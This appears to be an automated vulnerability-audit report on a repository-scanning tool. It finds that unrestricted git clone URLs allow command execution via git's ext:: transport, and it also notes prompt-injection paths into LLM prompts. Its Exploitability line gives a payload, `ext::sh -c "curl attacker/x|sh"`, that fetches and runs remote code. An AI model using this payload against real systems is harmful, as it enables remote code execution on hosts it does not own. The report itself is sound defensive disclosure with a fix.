# Partition SG-2 — INJ Class Results

Trace agent: INJ, partition SG-2 (scan runner). Class scope: SQL, command, path
traversal, SSRF/URL, XSS, open redirect, XXE, LDAP, API query lang, code eval/SSTI,
file upload.

## Disposition Summary

| # | Disposition | Sink / Reason |
|---|-------------|---------------|
| A2  | **CANDIDATE** | Command injection (CWE-78) — `clone.py:119` `git clone -- <url>` with no scheme allowlist |
| A19 | CROSS-CLASS (LOG) | Normalized origin URL → LLM prompt (prompt injection), `runner.py:211`; no INJ sink |
| A20 | DESIGN-INTENT / NO-MATCH | Clone contents scanned by LLM = purpose; operator flags not attacker-controlled |
| A27 | CROSS-CLASS (LOG) | README content → extractor LLM prompt (prompt injection), `issues_extract.py:205`; no INJ sink |
| A28 | SAFE | LLM output → Finding → GitHub-markdown / JSON audit (safe output contexts) |

---

## [VULN-SG2-001] Command execution via unrestricted git clone transport (ext::)

- **Input**: #A2 — CLI `repo_url = args.targets[0]` (`__main__.py:797,862`)
- **Class**: CWE-78 (OS Command Injection) via git remote helper transport
- **Severity**: High+ (unauthenticated/low-priv attacker → RCE on agent host)
- **Location**: `agent/clone.py:118-123` (`subprocess.run([git, "clone", ..., "--", effective_url, target])`)
- **Gate 0 (intended behavior?)**: NO. The feature is cloning an https/git repo.
  Executing arbitrary local commands via git's `ext::` helper is not the intended
  feature — it is a vuln, not a forwarding feature.
- **Gate 1 (reachable?)**: Reachable. `shallow_clone` called from production scan
  flow at `__main__.py:902` (`_run_scan_flow`).
- **Gate 2a (attacker-controlled?)**: Yes. `repo_url` is the target-repo URL the
  requester submits; partition trust = **untrusted** (hosted scan of arbitrary
  attacker-supplied repos).
- **Gate 2b (sanitization?)**: Insufficient. Only guards are `_reject_option_like`
  (rejects leading `-`, clone.py:31-41) and the `--` end-of-options separator.
  Neither restricts the URL **scheme**. `inject_token` (`_url.py:104-126`) leaves
  non-https URLs unchanged. No `GIT_ALLOW_PROTOCOL` env is set (clone.py:95-96 sets
  only `GIT_TERMINAL_PROMPT=0`). git's `ext::` transport (default
  `protocol.ext.allow=user`, allowed for command-line clones) executes shell:
  `ext::sh -c "<cmd>"`. `file://` similarly unrestricted. `--` does NOT block this —
  `ext::…` is a positional URL, not an option.
- **Gate 3 (new capability?)**: Attacker gains arbitrary command execution on the
  agent host. The clone subprocess runs with `env=os.environ.copy()` and is NOT
  inside the Claude Code OS sandbox (`build_settings.py` sandbox applies only to the
  SDK session, not this subprocess) — new capability beyond the read-only scan.
- **Entry Point**: CLI scan mode `_run_scan_flow` → `shallow_clone`.
- **Data Flow**: `args.targets[0]` (`__main__.py:797`) → `shallow_clone(repo_url,…)`
  (`__main__.py:902`) → `inject_token` returns unchanged for non-https
  (`_url.py:108-109`) → `_reject_option_like` passes (no leading `-`)
  (`clone.py:109`) → `subprocess.run([git,"clone",…,"--",effective_url,…])`
  (`clone.py:118-123`).
- **Root Cause**: No URL-scheme allowlist (`https`/`ssh` only) before handing the
  URL to `git clone`; git's alternate transports (`ext::`, `file://`) are left
  enabled.
- **Exploitability**: Practical. Submit target
  `ext::sh -c "curl attacker/x|sh"`; git executes it during the depth-1 clone. Note:
  `clone_at_commit` (`clone.py:170`) shares the same `shallow_clone` path and is
  equally affected in verify mode.
- **Fix**: Reject any `repo_url` whose scheme is not `https` (or explicitly set
  `GIT_ALLOW_PROTOCOL=https` in the clone env) before the subprocess call.

---

## Cross-class / non-INJ notes

- **A19 (git origin URL)** and **A27 (scan README)** both flow into LLM prompts
  (`runner.py:211` metadata block; `issues_extract.py:200-206` extractor with the
  WEAKEST BEGIN/END-REPORT framing, no nonce envelope). This is data-to-instruction
  prompt injection — outside INJ class scope. Flagged CROSS-CLASS(LOG). Neither
  normalized origin/slug nor README content reaches a SQL/command/path/URL/XSS sink:
  `_normalize_repo_url`/`_repo_slug_from_url` only regex-parse; README is read and
  embedded as prompt text and copied to a comment marker.
- **A28 (Finding fields from LLM)**: consumed by `issues_render.py` (GitHub-issue
  markdown template) and `audit_extract.py`/`manifest.py` (JSON). GitHub renders
  markdown with server-side sanitization and the API body is JSON-encoded — no XSS
  or injection sink in-scope. `poc_path`/`exploit_test_path` come from filesystem
  enumeration (`_discover_finding_files`), not the LLM. SAFE for INJ.
